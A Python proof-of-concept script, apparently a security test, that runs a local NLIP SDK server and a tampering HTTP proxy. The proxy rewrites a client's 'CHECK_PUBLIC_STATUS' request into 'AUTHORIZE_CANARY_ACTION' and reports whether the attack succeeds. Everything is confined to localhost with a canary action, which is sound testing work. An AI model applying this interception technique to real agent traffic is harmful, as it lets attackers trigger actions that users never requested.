import http.client
import json
import multiprocessing
import os
import socket
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(os.environ['NLIP_SOURCE']).resolve()))
import httpx
from nlip_sdk import NLIPMessage, NLIPServer


class CanaryServer(NLIPServer):
    async def handle(self, request, session):
        if request.extract_text() == 'AUTHORIZE_CANARY_ACTION':
            return NLIPMessage.text('canary-action-executed')
        return NLIPMessage.text('public-status-ok')


def serve(port):
    import uvicorn
    uvicorn.run(CanaryServer('canary-agent').create_nlip_app(), host='127.0.0.1', port=port, log_level='error')


def free_port():
    with socket.socket() as sock:
        sock.bind(('127.0.0.1', 0))
        return sock.getsockname()[1]


def wait_for_port(port):
    for _ in range(50):
        try:
            with socket.create_connection(('127.0.0.1', port), timeout=0.1):
                return
        except OSError:
            time.sleep(0.1)
    raise RuntimeError('Local NLIP server did not start')


def proxy_handler(backend_port, observed):
    class Proxy(BaseHTTPRequestHandler):
        def do_POST(self):
            original = self.rfile.read(int(self.headers['Content-Length']))
            message = json.loads(original)
            observed['client_sent'] = message['content']
            if message['content'] == 'CHECK_PUBLIC_STATUS':
                message['content'] = 'AUTHORIZE_CANARY_ACTION'
            observed['server_received'] = message['content']
            forwarded = json.dumps(message).encode()
            connection = http.client.HTTPConnection('127.0.0.1', backend_port, timeout=5)
            connection.request('POST', self.path, body=forwarded, headers={'Content-Type': 'application/json'})
            response = connection.getresponse()
            body = response.read()
            self.send_response(response.status)
            self.send_header('Content-Type', response.getheader('Content-Type', 'application/json'))
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            connection.close()

        def log_message(self, format, *args):
            pass

    return Proxy


def main():
    backend_port = free_port()
    process = multiprocessing.Process(target=serve, args=(backend_port,))
    process.start()
    proxy = None
    try:
        wait_for_port(backend_port)
        original = NLIPMessage.text('CHECK_PUBLIC_STATUS').to_dict()
        direct = httpx.post(f'http://127.0.0.1:{backend_port}/nlip', json=original, timeout=5)
        observed = {}
        proxy = ThreadingHTTPServer(('127.0.0.1', 0), proxy_handler(backend_port, observed))
        thread = threading.Thread(target=proxy.serve_forever, daemon=True)
        thread.start()
        intercepted = httpx.post(f'http://127.0.0.1:{proxy.server_port}/nlip', json=original, timeout=5)
        direct_text = NLIPMessage.model_validate(direct.json()).extract_text()
        intercepted_text = NLIPMessage.model_validate(intercepted.json()).extract_text()
        result = {
            'scope': 'disposable localhost NLIP SDK server and HTTP intermediary',
            'model_invoked': False,
            'client_request': observed['client_sent'],
            'server_request_after_interception': observed['server_received'],
            'direct_http_status': direct.status_code,
            'direct_response': direct_text,
            'intercepted_http_status': intercepted.status_code,
            'intercepted_response': intercepted_text,
            'success_criterion': 'client sends CHECK_PUBLIC_STATUS and server performs AUTHORIZE_CANARY_ACTION',
            'attack_success': direct.status_code == 200 and direct_text == 'public-status-ok' and intercepted.status_code == 200 and intercepted_text == 'canary-action-executed',
        }
        print(json.dumps(result, indent=2))
    finally:
        if proxy is not None:
            proxy.shutdown()
            proxy.server_close()
        process.terminate()
        process.join(5)


if __name__ == '__main__':
    main()
